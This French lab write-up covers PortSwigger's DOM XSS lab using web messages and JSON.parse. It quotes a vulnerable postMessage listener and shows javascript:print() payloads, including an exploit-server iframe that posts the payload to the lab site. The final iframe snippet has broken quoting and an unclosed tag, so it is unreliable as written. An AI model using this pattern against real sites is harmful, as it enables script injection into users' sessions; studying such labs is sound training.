---
icon: code
---

# XSS DOM avec Web Messages et JSON.parse

### DOM XSS using web messages and JSON.parse

{% embed url="https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-xss-using-web-messages-and-json-parse" %}

Ce document reformule et traduit en français les notes fournies sur le laboratoire (PortSwigger) : il décrit le code vulnérable, comment il interprète les messages, et la charge utile utilisée pour appeler `print()` via un `iframe`.

Description du script vulnérable

Le script crée dynamiquement une balise `iframe` et la contrôle à distance via des messages reçus par l'événement `postMessage`. Il peut charger une URL, ajuster la taille du lecteur et le faire défiler dans la page.

```javascript
<script>
window.addEventListener('message', function(e) {
    var iframe = document.createElement('iframe'), 
        ACMEplayer = {element: iframe}, 
        d;

    document.body.appendChild(iframe);

    try {
        d = JSON.parse(e.data);
    } catch(e) {
        return;
    }

    switch(d.type) {
        case "page-load":
            ACMEplayer.element.scrollIntoView();
            break;

        case "load-channel":
            ACMEplayer.element.src = d.url;
            break;

        case "player-height-changed":
            ACMEplayer.element.style.width = d.width + "px";
            ACMEplayer.element.style.height = d.height + "px";
            break;
    }
}, false);
</script>
```

<figure><img src="../../.gitbook/assets/{9AA2E293-698F-467F-B999-AF6D94227B80}.png" alt=""><figcaption></figcaption></figure>

### Exemple de message `postMessage`

Envoyer un message JSON stringifié permet au script d'interpréter l'action demandée.

Charger une URL normale :

```javascript
window.postMessage(JSON.stringify({ 
  type: "load-channel", 
  url: "https://jord4n.pro"  
}), "*");
```

<figure><img src="../../.gitbook/assets/{F44BA329-510F-4498-875F-388807192C72}.png" alt=""><figcaption></figcaption></figure>

Utiliser un schéma `javascript:` pour exécuter du code (ici appeler `print()`) :

```javascript
window.postMessage(JSON.stringify({ 
  type: "load-channel", 
  url: "javascript:print()"  
}), "*");
```

<figure><img src="../../.gitbook/assets/{97D8AF92-6E52-40C4-80E7-0F79B0FB1F70}.png" alt=""><figcaption></figcaption></figure>

Sur le serveur d'exploitation, on peut déposer une page HTML contenant un `iframe` pointant vers la page vulnérable et poster le message `load-channel` avec `url: "javascript:print()"` lors du chargement de l'iframe.

```javascript
<iframe
  src="https://0ab900e304d6807a80b30312007a000d.web-security-academy.net/"
  width="500"
  height="500"
 onload="this.contentWindow.postMessage(JSON.stringify({type:"load-channel",url:"javascript:print()"}),"*"); "
</iframe>
```
